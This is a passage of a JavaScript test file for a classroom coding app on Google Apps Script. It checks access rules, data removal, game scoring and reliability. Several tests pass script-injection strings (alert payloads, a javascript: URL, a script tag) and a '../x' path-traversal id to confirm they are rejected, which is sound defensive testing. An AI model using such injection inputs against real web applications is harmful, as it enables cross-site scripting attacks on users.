  data.madeSubs.c1[1].state = 'TURNED_IN';
  const fix = t('pushGrades', r.class_id, [L1, L6]);
  assert.deepEqual([fix.sent, fix.corrected, fix.returned, fix.checked], [1, 1, 2, 2]);
  assert.equal(data.madeSubs.c1[0].assignedGrade, 100);
  const calm = t('pushGrades', r.class_id, [L1, L6]);
  assert.deepEqual([calm.sent, calm.corrected, calm.returned, calm.checked, calm.assignments], [0, 0, 0, 2, 0]);
});

test('song rules: only real notes, owner edits, class sees published, teacher can remove', () => {
  const { ari: lyra, bea: milo, zed, teacher, cls } = setup();
  const data = JSON.stringify({ tempo: 120, scale: 'bright', lead: 'C5 . E5', bass: '', drums: 'k . s' });
  denied(() => lyra('saveSong', { name: 'bad', data: JSON.stringify({ lead: '";alert(1);//' }) }));
  denied(() => lyra('saveSong', { name: 'bad', data: 'not json' }));
  const s = lyra('saveSong', { name: 'theme', data, published: false });
  assert.equal(milo('listSongs', cls.id).length, 0);
  lyra('saveSong', { ...s, published: true });
  assert.equal(JSON.parse(milo('listSongs', cls.id)[0].data).lead, 'C5 . E5');
  denied(() => milo('saveSong', { ...s, name: 'stolen' }));
  denied(() => milo('deleteSong', s.id));
  denied(() => zed('listSongs', cls.id));
  teacher('deleteSong', s.id);
  assert.equal(lyra('mySongs').length, 0);
});

test('sprite rules: must be an image, owner edits, class sees published, teacher can remove', () => {
  const { ari, bea, zed, teacher, cls } = setup();
  const png = 'data:image/png;base64,AAAA';
  denied(() => ari('saveSprite', { name: 'bad', data_url: 'javascript:alert(1)' }));
  const s = ari('saveSprite', { name: 'hero', data_url: png, frames: 2, w: 16, h: 16, published: false });
  assert.equal(bea('listSprites', cls.id).length, 0);
  ari('saveSprite', { ...s, published: true });
  assert.equal(bea('listSprites', cls.id)[0].data_url, png);
  assert.equal(zed('mySprites').length, 0);
  denied(() => bea('saveSprite', { ...s, name: 'stolen' }));
  denied(() => bea('deleteSprite', s.id));
  const forged = bea('saveSprite', { name: 'mine', data_url: png, class_id: 'other', student_id: 'x', teacher_email: OWNER });
  assert.equal(forged.student_id, teacher('classBoard', cls.id).find((b) => b.display_name === 'Bea T').id);
  assert.equal(forged.class_id, cls.id);
  teacher('deleteSprite', s.id);
  assert.equal(ari('mySprites').length, 0);
});

test('rosters reject bad lines and duplicates without adding anyone', () => {
  const { teacher, cls } = setup();
  const before = teacher('listStudents', cls.id).length;
  denied(() => teacher('addStudents', cls.id, ['new1@school.test', 'no email here']));
  denied(() => teacher('addStudents', cls.id, ['new1@school.test', ARI]));
  denied(() => teacher('addStudents', cls.id, ['new1@school.test', 'NEW1@school.test']));
  denied(() => teacher('addStudents', cls.id, [OWNER]));
  assert.equal(teacher('listStudents', cls.id).length, before);
  teacher('addStudents', cls.id, ['Cam R\tcam@school.test', 'dee@school.test']);
  const names = teacher('listStudents', cls.id).map((s) => s.display_name);
  assert.ok(names.includes('Cam R') && names.includes('dee'));
});

test('removing a student deletes everything of theirs and ends their access', () => {
  const { server, ari, bea, teacher, cls, ids } = setup();
  ari('saveSprite', { name: 'h', data_url: 'data:image/png;base64,AA', published: true });
  teacher('giveAward', ids[ARI], 'helper', 'nice');
  teacher('removeStudent', ids[ARI]);
  assert.equal(server.as(ARI)('session').role, null);
  assert.equal(bea('listSprites', cls.id).length, 0);
  assert.ok(!teacher('classWork', cls.id).some((w) => w.student_id === ids[ARI]));
  assert.equal(server.sheets.get('Awards').getLastRow(), 1);
});

test('deleting a class removes its data, and leaves other classes alone', () => {
  const { server, teacher, other, zed, cls, clsB } = setup();
  zed('saveWork', 't1', { code: 'ZED', assets: {} });
  teacher('deleteClass', cls.id);
  assert.equal(server.as(ARI)('session').role, null);
  assert.equal(server.sheets.get('Grades').getLastRow(), 1);
  assert.equal(zed('myWorks')[0].code, 'ZED');
  assert.equal(other('listStudents', clsB.id).length, 1);
});

test('it also works as a standalone script, creating its own Sheet once', () => {
  const server = createServer({ owner: OWNER, bound: false });
  const t = server.as(OWNER);
  t('createClass', 'A');
  t('createClass', 'B');
  assert.equal(server.createdCount(), 1);
  assert.equal(t('listClasses').length, 2);
});

test('the built files load the way Apps Script loads them', () => {
  const server = createServer({ owner: OWNER, codeFile: '../dist/Code.gs', htmlDir: '../dist' });
  for (const name of ['Styles', 'P5', 'App']) assert.ok(server.run(OWNER, 'include_', name).length > 1000, name);
  const teacher = server.as(OWNER);
  const cls = teacher('createClass', 'P');
  teacher('addStudents', cls.id, [`Ari M, ${ARI}`]);
  const ari = server.as(ARI);
  let ml5 = '';
  for (let i = 0; ; i++) { const part = ari('libraryPart', i); if (!part) break; ml5 += part; }
  const original = readFileSync(new URL('../vendor/ml5.min.js', import.meta.url), 'utf8');
  // The pieces arrive compressed and marked; joined and unpacked they are the library, made safe to inline.
  assert.ok(ml5.startsWith('GZ1:'));
  const unpacked = gunzipSync(Buffer.from(ml5.slice(4).replace(/\s+/g, ''), 'base64')).toString('utf8');
  assert.equal(unpacked, original.replace(/<\/script/gi, '<\\/script').replace(/<!--/g, '<\\!--'));
});

test('Apps Script gets no large inline JavaScript to rewrite', () => {
  // Apps Script rewrites inline scripts and broke the bundle that way, so real code ships as base64.
  for (const f of ['Index', 'Styles', 'P5', 'App']) {
    const html = readFileSync(new URL(`../dist/${f}.html`, import.meta.url), 'utf8');
    for (const [, attrs, body] of html.matchAll(/<script([^>]*)>([\s\S]*?)<\/script>/g)) {
      if (/text\/plain/.test(attrs)) {
        if (/base64/.test(attrs)) assert.match(body, /^[A-Za-z0-9+/=\s]*$/, `${f}: base64 block`);
        continue;
      }
      assert.ok(body.length < 4000, `${f}: inline script of ${body.length} characters`);
      assert.doesNotMatch(body, /`/, `${f}: template literal in an inline script`);
    }
  }
});

test('a batch follows the same access rules as single calls', () => {
  const { server, cls, ids } = setup();
  const r = server.raw(ARI, 'batch', [[['myWorks', []], ['classWork', [cls.id]], ['getWorkFull', [ids.bea]], ['batch', [[]]], ['session', []]]]);
  assert.equal(r.ok, true);
  const [mine, classWork, other, nested, session] = r.data;
  assert.equal(mine.ok, true);
  assert.equal(classWork.ok, false);
  assert.equal(other.ok, false);
  assert.equal(nested.ok, false);
  assert.equal(session.data.role, 'student');
  assert.equal(server.raw(ARI, 'batch', [Array.from({ length: 13 }, () => ['myWorks', []])]).ok, false);
  assert.equal(server.raw(STRANGER, 'batch', [[['myWorks', []]]]).data[0].ok, false);
  assert.ok(!JSON.stringify(r).includes('BEA'));
});

test('the teacher opens and closes the Music Maker for each class', () => {
  const { teacher, other, ari, zed, cls, clsB } = setup();
  const song = { name: 'theme', data: JSON.stringify({ tempo: 120, scale: 'bright', lead: 'C5 . E5', bass: '', drums: 'k . s' }) };
  assert.ok(ari('saveSong', song));
  teacher('setMusicOpen', cls.id, false);
  assert.throws(() => ari('saveSong', song), /closed the Music Maker/);
  assert.equal(ari('session').class.music_open, false);
  assert.ok(zed('saveSong', song), 'other classes keep their own setting');
  denied(() => ari('setMusicOpen', cls.id, true));
  denied(() => other('setMusicOpen', cls.id, true));
  teacher('setMusicOpen', cls.id, true);
  assert.ok(ari('saveSong', song));
  assert.equal(teacher('createClass', 'New').music_open ?? false, false, 'a new class starts closed');
  void clsB;
});

test('step progress is saved at the end of the row, so existing rows keep their columns', () => {
  const { server, ari, teacher, cls, ids } = setup();
  const before = server.sheets.get('Works').grid.map((r) => r.slice(0, 26));
  ari('saveWork', 't3', { code: 'let x = 1;', assets: {}, step_at: 3 });
  assert.equal(ari('myWorks').find((w) => w.lesson_id === 't3').step_at, 3);
  ari('saveWork', 't3', { code: 'let x = 2;', assets: {} });
  assert.equal(ari('myWorks').find((w) => w.lesson_id === 't3').step_at, 3, 'a save without a step keeps the old one');
  assert.equal(ari('saveWork', 't3', { code: 'let x = 1;', assets: {}, step_at: 1 }).step_at, 3, 'an old tab cannot take progress back');
  assert.equal(ari('saveWork', 't3', { code: 'x', assets: {}, step_at: 999 }).step_at, 40);
  const board = teacher('classBoard', cls.id).find((s) => s.id === ids[ARI]);
  assert.equal(board.works.find((w) => w.lesson_id === 't3').step_at, 40);
  // Rows saved before this field existed read back with their code intact and step 0.
  assert.deepEqual(server.sheets.get('Works').grid.slice(0, before.length).map((r) => r.slice(0, 26)), before);
  assert.equal(ari('myWorks').find((w) => w.lesson_id === 't1').step_at, 0);
  assert.equal(teacher('getWorkFull', ari('myWorks').find((w) => w.lesson_id === 't1').id).code, 'ARI SECRET CODE');
});

test('Trail Quest: time is earned by lessons, runs are held to what was possible, classes stay apart', () => {
  const { server, teacher, other, ari, bea, zed, cls, clsB, ids } = setup();
  // Closed until the teacher opens it, and only the class's teacher can.
  assert.equal(ari('worldState').mode, '');
  denied(() => ari('worldEnter'));
  denied(() => ari('setWorld', cls.id, { mode: 'free' }));
  denied(() => other('setWorld', cls.id, { mode: 'free' }));
  assert.deepEqual(teacher('setWorld', cls.id, { mode: 'earned', mins: 2 }), { world_mode: 'earned', world_mins: 2 });

  // Ari has only saved, not submitted, so no time yet. Bea submitted one lesson: 2 minutes.
  assert.equal(ari('worldState').seconds_left, 0);
  denied(() => ari('worldEnter'));
  assert.equal(bea('worldState').seconds_left, 120);
  assert.equal(bea('worldEnter').run_seconds, 120);
  denied(() => zed('worldEnter'), 'another class is still closed');

  // The browser can't claim more time or coins than the run allowed.
  const after = bea('worldRun', { seconds: 4, coins: 99999 });
  assert.equal(after.best, 40 + 4 * 20);
  assert.equal(after.floor, 1, 'no floor was claimed, so it counts as the first');
  assert.ok(after.seconds_left >= 115 && after.seconds_left <= 120);
  denied(() => bea('worldRun', { seconds: 1, coins: 5 }), 'a run can only be reported once');
  assert.equal(bea('worldState').runs, 1);

  // A run that is never reported still costs time, but never more than it was allowed.
  bea('worldEnter');
  const row = server.sheets.get('World').grid[1];
  const col = server.sheets.get('World').grid[0].indexOf('started_ms');
  row[col] = String(Date.now() - 3600000);
  assert.equal(bea('worldState').seconds_left, 0);
  denied(() => bea('worldEnter'));

  // Open to everyone: no time is charged, and the board shows only this class.
  teacher('setWorld', cls.id, { mode: 'free', mins: 2 });
  assert.equal(ari('worldEnter').run_seconds, 300);
  const board = ari('worldRun', { seconds: 2, coins: 10 }).board;
  assert.deepEqual(board.map((b) => b.display_name).sort(), ['Ari M', 'Bea T']);
  other('setWorld', clsB.id, { mode: 'free' });
  zed('worldEnter');
  assert.equal(zed('worldRun', { seconds: 1, coins: 1 }).board.length, 1);
  const text = JSON.stringify(ari('worldState'));
  assert.ok(!text.includes('@') && !text.includes('PRIVATE FEEDBACK'), 'no emails or grades');

  // Removing a student removes their Quest record.
  teacher('removeStudent', ids[BEA]);
  assert.equal(ari('worldState').board.length, 1);
});

test('Trail Quest ghosts: a best run can be raced by classmates, and only by them', () => {
  const { teacher, other, ari, bea, zed, cls, clsB } = setup();
  teacher('setWorld', cls.id, { mode: 'free' });
  other('setWorld', clsB.id, { mode: 'free' });
  const path = 'p' + '0a0b'.repeat(10);
  bea('worldEnter');
  // A run can't claim to be deeper than its time allowed, and a path may include trips down the stairs.
  const first = bea('worldRun', { seconds: 5, coins: 30, seed: 4242, path, floor: 50 });
  assert.equal(first.board[0].seed, 4242);
  assert.equal(first.floor, 2);
  assert.equal(first.board[0].floor, 2);
  bea('worldEnter');
  assert.equal(bea('worldRun', { seconds: 0, coins: 1, seed: 1, path: 'pzzzz0a0b', floor: 1 }).floor, 2, 'the deepest floor is kept');
  assert.ok(!JSON.stringify(first).includes(path), 'the board does not carry paths');
  const ghosts = ari('worldGhosts', 4242);
  assert.equal(ghosts.length, 1);
  assert.equal(ghosts[0].display_name, 'Bea T');
  assert.equal(ghosts[0].path, path);
  assert.deepEqual(ari('worldGhosts', 9999), []);
  assert.deepEqual(zed('worldGhosts', 4242), [], 'another class sees nothing');

  // A worse run keeps the old ghost. A better one replaces it. A path in the wrong form is left out.
  bea('worldEnter');
  bea('worldRun', { seconds: 5, coins: 10, seed: 7, path: 'p' + '1111'.repeat(3) });
  assert.equal(ari('worldGhosts', 4242).length, 1);
  bea('worldEnter');
  assert.equal(bea('worldRun', { seconds: 6, coins: 60, seed: 8, path: 'p<script>alert(1)</script>' }).best, 60);
  assert.equal(ari('worldGhosts', 8).length, 0);
  assert.equal(ari('worldGhosts', 4242)[0].best, 60, 'the score updates but the old ghost stays');
  bea('worldEnter');
  bea('worldRun', { seconds: 7, coins: 70, seed: 8, path: 'p' + 'zz00'.repeat(4) });
  assert.equal(ari('worldGhosts', 8).length, 1);
  assert.equal(ari('worldGhosts', 4242).length, 0);
});

test('lesson ratings: students rate their own lessons, and the teacher sees totals without names', () => {
  const { teacher, other, ari, bea, zed, cls, clsB, ids } = setup();
  denied(() => ari('rateLesson', 't1', { stars: 0 }));
  denied(() => ari('rateLesson', 't1', { stars: 9 }));
  denied(() => ari('rateLesson', 't9', { stars: 4 }), 'a lesson they never started');
  denied(() => ari('rateLesson', '../x', { stars: 4 }));
  denied(() => teacher('rateLesson', 't1', { stars: 4 }));
  ari('rateLesson', 't1', { stars: 2, confusing: ['where', 'errors', 'made-up'], step: 3, comment: 'I got lost on the sun step' });
  ari('rateLesson', 't1', { stars: 3, confusing: ['where', 'errors', 'made-up'], step: 3, comment: 'I got lost on the sun step' });
  bea('rateLesson', 't1', { stars: 5, confusing: ['nothing', 'code'], step: 2, comment: '' });

  denied(() => ari('lessonRatings', cls.id));
  denied(() => other('lessonRatings', cls.id));
  const [t1] = teacher('lessonRatings', cls.id);
  assert.equal(t1.count, 2, 'rating again replaces the first rating');
  assert.equal(t1.average, 4);
  assert.deepEqual(t1.stars, [0, 0, 1, 0, 1]);
  assert.deepEqual(t1.confusing, { where: 1, errors: 1, nothing: 1 }, 'only known reasons, and "nothing" stands alone');
  assert.deepEqual(t1.steps, { 3: 1 });
  assert.deepEqual(t1.comments, ['I got lost on the sun step']);
  const text = JSON.stringify(teacher('lessonRatings', cls.id));
  assert.ok(!text.includes(ids[ARI]) && !text.includes('Ari') && !text.includes('@'), 'no names, ids, or emails');
  assert.deepEqual(other('lessonRatings', clsB.id), []);
  teacher('removeStudent', ids[ARI]);
  assert.equal(teacher('lessonRatings', cls.id)[0].count, 1);
  void zed;
});

test('confusing flags and first tries: per student, added up for the teacher without names', () => {
  const { teacher, other, ari, bea, zed, cls, ids } = setup();
  denied(() => ari('flagStep', 't1', 'step:99x', 'unclear', ''));
  denied(() => ari('flagStep', 't1', 'step:2', 'made-up', ''));
  denied(() => teacher('flagStep', 't1', 'step:2', 'unclear', ''));
  ari('flagStep', 't1', 'step:2', 'unclear', 'where does the sun line go');
  ari('flagStep', 't1', 'step:2', 'broken', 'my code says error');
  bea('flagStep', 't1', 'step:2', 'unclear', '');
  bea('flagStep', 't1', 'quiz:1', 'hard', '');
  bea('flagStep', 't1', 'quiz:1', '', '');
  assert.deepEqual(ari('myFlags', 't1'), [{ target: 'step:2', reason: 'broken' }], 'flagging again replaces, and only your own show');

  // The first try on each check question is kept, whatever is sent later.
  ari('saveWork', 't1', { code: 'x', assets: {}, quiz_first: { 0: false, 1: true, junk: true } });
  ari('saveWork', 't1', { code: 'x', assets: {}, quiz_first: { 0: true, 2: true } });
  assert.deepEqual(ari('myWorks').find((w) => w.lesson_id === 't1').quiz_first, { 0: false, 1: true, 2: true });

  const t1 = teacher('lessonRatings', cls.id).find((l) => l.lesson_id === 't1');
  assert.equal(t1.started, 2);
  assert.equal(t1.finished, 1);
  assert.deepEqual(t1.flags, { 'step:2': { count: 2, reasons: { broken: 1, unclear: 1 }, notes: ['my code says error'] } });
  assert.deepEqual(t1.quiz['0'], { tries: 1, missed: 1 });
  denied(() => other('lessonRatings', cls.id));
  const text = JSON.stringify(teacher('lessonRatings', cls.id));
  assert.ok(!text.includes(ids[ARI]) && !text.includes('Ari') && !text.includes('@'));

  // Rating a lesson shows on the board only as a count, which earns XP.
  bea('rateLesson', 't1', { stars: 4, hardest: 'the sun', better: 'more pictures' });
  const board = ari('classBoard', cls.id);
  assert.equal(board.find((s) => s.id === ids[BEA]).rated, 1);
  assert.ok(!JSON.stringify(board).includes('more pictures'));
  assert.deepEqual(teacher('lessonRatings', cls.id).find((l) => l.lesson_id === 't1').better, ['more pictures']);
  void zed;
});

test('"I\'m stuck": one open request per student, seen and cleared only by their teacher', () => {
  const { teacher, other, ari, bea, zed, cls, clsB, ids } = setup();
  assert.deepEqual(ari('myHelp'), { open: false, helper: '' });
  ari('askHelp', 't1', 2, 'x'.repeat(300));
  ari('askHelp', 't1', 2, 'I cannot find line 6');
  bea('askHelp', 't3', 0, '');
  assert.deepEqual(ari('myHelp'), { open: true, helper: '' });
  denied(() => ari('helpRequests', cls.id));
  denied(() => other('helpRequests', cls.id));
  denied(() => other('markHelped', cls.id, ids[ARI]));
  const list = teacher('helpRequests', cls.id);
  assert.deepEqual(list.map((h) => [h.display_name, h.lesson_id, h.step, h.note]), [['Ari M', 't1', 2, 'I cannot find line 6'], ['Bea T', 't3', 0, '']]);
  assert.ok(!JSON.stringify(list).includes('@'), 'no emails');
  assert.deepEqual(other('helpRequests', clsB.id), []);

  teacher('markHelped', cls.id, ids[ARI]);
  assert.deepEqual(ari('myHelp'), { open: false, helper: '' });
  bea('cancelHelp');
  assert.deepEqual(teacher('helpRequests', cls.id), []);
  // Asking twice about the same step counts once; the report still knows the step needed help.
  assert.deepEqual(teacher('lessonRatings', cls.id).find((l) => l.lesson_id === 't1').help, { 2: 1 });
  assert.deepEqual(ari('myFlags', 't1'), [], 'a help request is not a "confusing" flag');
  void zed;
});

test('one student at a time: display settings, bonus XP and the wizard role', () => {
  const { teacher, other, ari, bea, zed, cls, ids } = setup();
  // Only this student's teacher, only settings the Display panel offers.
  denied(() => other('setStudentExtras', ids[ARI], { wizard: true }));
  denied(() => ari('setStudentExtras', ids[ARI], { wizard: true }));
  denied(() => other('giveXP', ids[ARI], 25, ''));
  denied(() => ari('giveXP', ids[ARI], 25, ''));
  const set = teacher('setStudentExtras', ids[ARI], { display: { lang: 'pt-BR', textSize: 130, autoRead: true, theme: 'pink', evil: '<script>' } });
  assert.deepEqual(set.display, { lang: 'pt-BR', textSize: 130, autoRead: true });
  assert.ok(set.display_at > 0);
  const me = ari('session').student.extras;
  assert.deepEqual(me.display, { lang: 'pt-BR', textSize: 130, autoRead: true });
  assert.equal(me.wizard, false);
  assert.deepEqual(bea('session').student.extras.display, {}, 'nobody else is changed');
  // Saving a character afterwards keeps what the teacher set.
  ari('updateProfile', { avatar: { skin: 1 } });
  assert.equal(ari('session').student.extras.display.textSize, 130);

  // Bonus XP: fixed amounts, as an award classmates can see like a badge.
  denied(() => teacher('giveXP', ids[ARI], 5000, ''));
  teacher('giveXP', ids[ARI], 25, 'Helped set up the room');
  teacher('giveXP', ids[ARI], 10, '');
  const awards = teacher('classBoard', cls.id).find((x) => x.id === ids[ARI]).awards;
  assert.deepEqual(awards.map((a) => a.badge_id).sort(), ['xp:10', 'xp:25']);

  // A wizard sees who is stuck, says they are coming, and earns XP when the request closes.
  bea('askHelp', 't3', 1, 'private note');
  assert.deepEqual(ari('helpBoard'), [], 'not a wizard yet');
  denied(() => ari('offerHelp', ids[BEA]));
  teacher('setStudentExtras', ids[ARI], { wizard: true });
  assert.equal(ari('session').student.extras.wizard, true);
  assert.equal(ari('session').student.extras.display.textSize, 130, 'the display settings stayed');
  const board = ari('helpBoard');
  assert.deepEqual(board.map((h) => [h.display_name, h.lesson_id, h.step, h.mine]), [['Bea T', 't3', 1, false]]);
  assert.ok(!JSON.stringify(board).includes('private note') && !JSON.stringify(board).includes('@'), 'no notes or emails for classmates');
  denied(() => zed('offerHelp', ids[BEA]));
  ari('offerHelp', ids[BEA]);
  assert.equal(ari('helpBoard')[0].mine, true);
  assert.deepEqual(bea('myHelp'), { open: true, helper: 'Ari M' });
  bea('cancelHelp');
  const after = teacher('classBoard', cls.id).find((x) => x.id === ids[ARI]).awards;
  assert.equal(after.filter((a) => a.badge_id === 'xp:15' && a.note === 'Helped a classmate').length, 1);
  // A wizard cannot earn from their own request, and only a few times a day.
  ari('askHelp', 't1', 0, '');
  denied(() => ari('offerHelp', ids[ARI]));
  ari('cancelHelp');
  for (let i = 0; i < 8; i++) { bea('askHelp', 't3', i, ''); ari('offerHelp', ids[BEA]); teacher('markHelped', cls.id, ids[BEA]); }
  const total = teacher('classBoard', cls.id).find((x) => x.id === ids[ARI]).awards.filter((a) => a.note === 'Helped a classmate').length;
  assert.equal(total, 5, 'at most five a day');
});

// Reliability: an error must never look like "no data", and a class must stay under Google's limits.
// See the reliability notes in CLAUDE.md.
function classOf(n = 3) {
  const server = createServer({ owner: OWNER, bound: false });
  const teacher = server.as(OWNER);
  const cls = teacher('createClass', 'Period 1');
  const kids = Array.from({ length: n }, (_, i) => `kid${i}@school.test`);
  teacher('addStudents', cls.id, kids.map((k, i) => `Kid ${i}, ${k}`));
  return { server, teacher, cls, kids };
}

test('reliability: failing to open the Sheet says busy and never makes a new one', () => {
  const { server, teacher, cls, kids } = classOf();
  server.as(kids[0])('saveWork', 't1', { code: 'mine', assets: {} });
  const id = server.props.get('DATA_SHEET_ID');
  const books = server.books.size;
  server.fail.open = true;
  for (const [who, method, args] of [[OWNER, 'listClasses', []], [OWNER, 'session', []], [kids[0], 'session', []], [kids[0], 'myWorks', []], [kids[0], 'saveWork', ['t1', { code: 'x', assets: {} }]], [kids[1], 'classBoard', [cls.id]]]) {
    const r = server.raw(who, method, args);
    assert.equal(r.ok, false, method);
    assert.match(r.error, /^BUSY:/, method);
  }
  assert.equal(server.props.get('DATA_SHEET_ID'), id);
  assert.equal(server.books.size, books);
  assert.equal(server.createdCount(), 1);
  server.fail.open = false;
  assert.equal(teacher('listClasses').length, 1);
  assert.equal(teacher('listStudents', cls.id).length, 3);
  assert.equal(server.as(kids[0])('myWorks')[0].code, 'mine');
});

test('reliability: a deleted or unreachable Sheet is an error, not a fresh start', () => {
  const { server } = classOf();
  server.props.set('DATA_SHEET_ID', 'gone-000000000000000000000');
  assert.match(server.raw(OWNER, 'listClasses').error, /^BUSY:/);
  assert.equal(server.createdCount(), 1);
  assert.equal(server.props.get('DATA_SHEET_ID'), 'gone-000000000000000000000');
});

test('reliability: a bound script remembers its Sheet and keeps a history', () => {
  const server = createServer({ owner: OWNER });
  server.as(OWNER)('listClasses');
  assert.equal(server.createdCount(), 0);
  assert.equal(server.props.get('DATA_SHEET_ID'), 'fake-sheet-000000000000000');
  assert.equal(JSON.parse(server.props.get('DATA_SHEET_HISTORY')).length, 1);
});

test('reliability: a failed read never saves a blank over real work', () => {
  const { server, kids } = classOf();
  const kid = server.as(kids[0]);
  kid('saveWork', 't1', { code: 'real work', assets: {}, step_at: 4 });
  kid('updateProfile', { game_name: 'Sky Dash' });
  const before = JSON.stringify([...server.current().tabs].map(([n, t]) => [n, t.grid]));
  server.fail.reads = true;
  for (const [method, args] of [['saveWork', ['t1', { code: '', assets: {} }]], ['submitWork', ['t1', { code: '', assets: {} }]], ['updateProfile', [{ game_name: '' }]], ['rateLesson', ['t1', { stars: 1 }]], ['askHelp', ['t1', 0, '']]]) {
    assert.equal(server.raw(kids[0], method, args).ok, false, method);
  }
  server.fail.reads = false;
  assert.equal(JSON.stringify([...server.current().tabs].map(([n, t]) => [n, t.grid])), before);
  assert.equal(kid('myWorks')[0].code, 'real work');
});

test('reliability: a save that cannot get its turn says busy and changes nothing', () => {
  const { server, kids } = classOf();
  const kid = server.as(kids[0]);
  kid('saveWork', 't1', { code: 'first', assets: {} });
  server.fail.busyLock = true;
  assert.match(server.raw(kids[0], 'saveWork', ['t1', { code: 'second', assets: {} }]).error, /^BUSY:/);
  server.fail.busyLock = false;
  assert.equal(kid('myWorks')[0].code, 'first');
});

test('reliability: one student action reads a few rows, however many students there are', () => {
  const { server, teacher, cls, kids } = classOf(2);
  teacher('addStudents', cls.id, Array.from({ length: 300 }, (_, i) => `Filler ${i}, filler${i}@school.test`));
  for (let i = 0; i < 300; i += 7) for (const lesson of ['t1', 't2', 't3']) server.as(`filler${i}@school.test`)('saveWork', lesson, { code: 'x', assets: {} });
  const kid = server.as(kids[1]);
  kid('saveWork', 't1', { code: 'a', assets: {} });
  kid('saveWork', 't2', { code: 'a', assets: {} });
  for (const [method, args, most] of [['session', [], 100], ['saveWork', ['t2', { code: 'b', assets: {}, step_at: 2 }], 200], ['submitWork', ['t1', { code: 'b', assets: {} }], 200], ['myWorks', [], 200], ['myWorks', [[]], 200], ['myHelp', [], 100]]) {
    server.cellsRead();
    kid(method, ...args);
    const cells = server.cellsRead();
    assert.ok(cells < most, `${method} read ${cells} cells`);
  }
});

test('reliability: who someone is, is remembered, and forgotten the moment it changes', () => {
  const { server, teacher, ari, cls, ids } = setup();
  ari('session');
  // Remembered: a second request reads no Teachers or Students cells to find out who is asking.
  const before = ['Teachers', 'Students'].map((n) => server.sheets.get(n).reads);
  ari('myHelp');
  assert.deepEqual(['Teachers', 'Students'].map((n) => server.sheets.get(n).reads), before);
  // The teacher changes this student's road: the very next request sees it.
  teacher('setStudentPath', ids[ARI], 'platformer');
  assert.equal(ari('session').student.path, 'platformer');
  // The student changes their own character: seen at once, and written to their own row.
  ari('updateProfile', { avatar: { hat: 'cap' } });
  assert.equal(ari('session').student.avatar.hat, 'cap');
  // Someone added to a roster gets in straight away, even having just been turned away.
  assert.equal(server.as(STRANGER)('session').role, null);
  teacher('addStudents', cls.id, [`New Kid, ${STRANGER}`]);
  assert.equal(server.as(STRANGER)('session').role, 'student');
  // Someone removed is out on their next request.
  teacher('removeStudent', ids[ARI]);
  assert.equal(ari('session').role, null);
  denied(() => ari('saveWork', 't1', { code: 'still here?', assets: {} }));
});

test('reliability: removing a student above never sends another student\'s save or profile to the wrong row', () => {
  const { server, teacher, ari, bea, cls, ids } = setup();
  teacher('addStudents', cls.id, ['Cy K, cy@school.test']);
  const cy = server.as('cy@school.test');
  cy('saveWork', 't1', { code: 'CY ONE', assets: {} });
  cy('session');
  // Ari's rows sit above Cy's in both tabs. Removing Ari moves Cy's rows up by one.
  teacher('removeStudent', ids[ARI]);
  cy('saveWork', 't1', { code: 'CY TWO', assets: {}, step_at: 3 });
  cy('updateProfile', { avatar: { hat: 'crown' } });
  const mine = cy('myWorks');
  assert.equal(mine.length, 1);
  assert.equal(mine[0].code, 'CY TWO');
  assert.equal(cy('session').student.avatar.hat, 'crown');
  // Bea, whose rows are also nearby, is untouched.
  const beas = bea('myWorks');
  assert.equal(beas.length, 1);
  assert.equal(beas[0].code, 'BEA CODE');
  assert.equal(bea('session').student.display_name, 'Bea T');
  assert.ok(!bea('session').student.avatar || bea('session').student.avatar.hat !== 'crown');
});

test('reliability: a routine save finds its row without searching, and a first save still makes exactly one row', () => {
  const { server, ari } = setup();
  ari('saveWork', 't2', { code: 'one', assets: {} });
  ari('saveWork', 't2', { code: 'two', assets: {} });
  server.cellsRead();
  ari('saveWork', 't2', { code: 'three', assets: {} });
  assert.ok(server.cellsRead() < 80, 'a repeat save reads little');
  const mine = ari('myWorks').filter((w) => w.lesson_id === 't2');
  assert.equal(mine.length, 1);
  assert.equal(mine[0].code, 'three');
});

test('reliability: a page can ask for a student\'s lessons without their code, and gets code only where it asks', () => {
  const { server, teacher, bea, ari, cls, beaWork } = setup();
  bea('saveWork', 't2', { code: 'BEA TWO', assets: { a: 1 }, files: { 'extra.js': 'let x;' }, step_at: 4 });
  // Other students' rows in between, so Bea's rows are not next to each other.
  teacher('addStudents', cls.id, Array.from({ length: 40 }, (_, i) => `Filler ${i}, f${i}@school.test`));
  for (let i = 0; i < 40; i++) server.as(`f${i}@school.test`)('saveWork', 't1', { code: `F${i}`, assets: {} });
  bea('saveWork', 't3', { code: 'BEA THREE', assets: {} });

  const light = bea('myWorks', []);
  assert.deepEqual(light.map((w) => w.lesson_id).sort(), ['t1', 't2', 't3']);
  for (const w of light) { assert.equal(w.full, false); assert.equal(w.code, undefined); assert.equal(w.files, undefined); assert.equal(w.student_id, light[0].student_id); }
  const t1 = light.find((w) => w.lesson_id === 't1');
  assert.equal(t1.id, beaWork.id);
  assert.equal(t1.status, 'approved');
  assert.equal(t1.reflection, 'BEA REFLECTION');
  assert.equal(t1.grade.feedback, 'PRIVATE FEEDBACK');
  assert.equal(light.find((w) => w.lesson_id === 't2').step_at, 4);

  const some = bea('myWorks', ['t2', 'zz']);
  const t2 = some.find((w) => w.lesson_id === 't2');
  assert.equal(t2.code, 'BEA TWO');
  assert.deepEqual(t2.files, { 'extra.js': 'let x;' });
  assert.notEqual(t2.full, false);
  assert.equal(some.find((w) => w.lesson_id === 't3').full, false);

  // Asked the old way, everything still comes whole.
  const all = bea('myWorks');
  assert.deepEqual(all.map((w) => w.code).sort(), ['BEA CODE', 'BEA THREE', 'BEA TWO']);
  // And never anyone else's.
  assert.ok(!JSON.stringify(light).includes('ARI SECRET') && !JSON.stringify(light).includes('F1'));
  assert.equal(ari('myWorks', []).length, 1);
});

test('reliability: the class board is built once and shared, and changes still show', () => {
  const { server, cls, kids } = classOf();
  server.as(kids[0])('classBoard', cls.id);
  server.cellsRead();
  const board = server.as(kids[1])('classBoard', cls.id);
  assert.ok(server.cellsRead() < 60, 'the second student got the shared copy');
  assert.equal(board.length, 3);
  // A student who is not in the class still can't have it.
  const other = server.as(OWNER)('createClass', 'Period 2');
  assert.equal(server.raw(kids[0], 'classBoard', [other.id]).ok, false);
  // Changes that show on the board replace the shared copy at once.
  server.as(kids[0])('updateProfile', { game_name: 'Sky Dash' });
  assert.equal(server.as(kids[1])('classBoard', cls.id).find((s) => s.game_name === 'Sky Dash').display_name, 'Kid 0');
  server.as(kids[2])('saveWork', 't1', { code: 'x', assets: {}, checks_passed: 99999 });
  assert.equal(server.as(kids[1])('classBoard', cls.id).filter((s) => s.works.length).length, 1);
